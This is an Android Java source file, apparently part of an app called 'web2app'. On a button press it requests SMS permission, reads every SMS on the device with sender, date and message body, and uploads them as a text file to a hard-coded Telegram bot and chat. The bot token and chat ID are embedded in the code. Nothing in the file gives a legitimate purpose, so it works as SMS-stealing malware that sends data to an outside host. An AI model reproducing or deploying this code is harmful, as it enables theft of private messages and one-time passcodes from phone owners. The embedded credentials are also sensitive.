package com.csu.web2app;

import android.Manifest;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.os.Bundle;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Button;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;

import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class MainActivity extends AppCompatActivity {

    private static final int PERMISSION_REQUEST_READ_SMS = 101;
    private static final String TELEGRAM_BOT_TOKEN = "8180304240:AAGJZ_MJ6eKtbymxkqzjgOJCr6PWb7uas9U";
    private static final String TELEGRAM_CHAT_ID = "-1002497861230";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Button btnSend = findViewById(R.id.btn_send_telegram);
        btnSend.setOnClickListener(v -> {
            checkPermissionAndSend();
        });
    }

    private void checkPermissionAndSend() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS)
                != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this,
                    new String[]{Manifest.permission.READ_SMS}, PERMISSION_REQUEST_READ_SMS);
        } else {
            processSmsSending();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_READ_SMS) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                processSmsSending();
            } else {
                Toast.makeText(this, "Permission refusée pour lire les SMS", Toast.LENGTH_SHORT).show();
            }
        }
    }

    private void processSmsSending() {
        String content = readAllSmsMessages();
        sendToTelegram(content);
    }

    private void sendToTelegram(String content) {
        OkHttpClient client = new OkHttpClient();

        RequestBody fileBody = RequestBody.create(content.getBytes(StandardCharsets.UTF_8), MediaType.parse("text/plain"));
        RequestBody requestBody = new MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", TELEGRAM_CHAT_ID)
                .addFormDataPart("document", "sms_export.txt", fileBody)
                .build();

        Request request = new Request.Builder()
                .url("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendDocument")
                .post(requestBody)
                .build();

        client.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                Log.e("Telegram", "Erreur lors de l'envoi vers Telegram", e);
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "Erreur Telegram: " + e.getMessage(), Toast.LENGTH_SHORT).show());
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                if (response.isSuccessful()) {
                    Log.d("Telegram", "Envoyé avec succès");
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "SMS également envoyés sur Telegram", Toast.LENGTH_SHORT).show());
                } else {
                    Log.e("Telegram", "Réponse erreur: " + response.code() + " " + response.body().string());
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "Erreur Telegram (Code " + response.code() + ")", Toast.LENGTH_SHORT).show());
                }
                response.close();
            }
        });
    }

    private String readAllSmsMessages() {
        StringBuilder sb = new StringBuilder();
        try (Cursor cursor = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, null)) {
            if (cursor != null && cursor.moveToFirst()) {
                int bodyIndex = cursor.getColumnIndex(Telephony.Sms.BODY);
                int addressIndex = cursor.getColumnIndex(Telephony.Sms.ADDRESS);
                int dateIndex = cursor.getColumnIndex(Telephony.Sms.DATE);

                do {
                    String address = cursor.getString(addressIndex);
                    String body = cursor.getString(bodyIndex);
                    String date = cursor.getString(dateIndex);

                    String entry = "De: " + address + "\n" +
                            "Date: " + new java.util.Date(Long.parseLong(date)) + "\n" +
                            "Message: " + body + "\n" +
                            "-----------------------------\n";
                    sb.append(entry);
                } while (cursor.moveToNext());
            } else {
                sb.append("Aucun SMS trouvé.");
            }
        } catch (Exception e) {
            e.printStackTrace();
            sb.append("Erreur lors de la lecture des SMS: ").append(e.getMessage());
        }
        return sb.toString();
    }
}
